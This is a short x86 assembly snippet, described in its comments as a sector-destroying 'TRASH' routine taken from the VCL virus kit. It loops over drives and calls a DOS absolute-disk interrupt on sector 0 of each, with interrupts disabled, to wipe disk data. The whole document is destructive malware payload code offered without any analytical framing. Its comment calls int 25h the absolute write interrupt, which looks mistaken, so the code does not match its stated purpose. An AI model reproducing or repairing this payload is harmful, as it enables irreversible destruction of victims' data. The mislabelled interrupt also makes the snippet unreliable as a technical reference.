;These routines were pulled from the VCL
;This is a TRASH routine for destroying sectors


		mov	ax,0002h		; First argument is 2
		mov	cx,0001h		; Second argument is 1
		cli				; Disable interrupts (no Ctrl-C)
		cwd				; Clear DX (start with sector 0)
trash_loop:	int	025h			; DOS absolute write interrupt
		dec	ax			; Select the previous disk
		cmp	ax,-1			; Have we gone too far?
		jne	trash_loop		; If not, repeat with new drive
		sti				; Restore interrupts

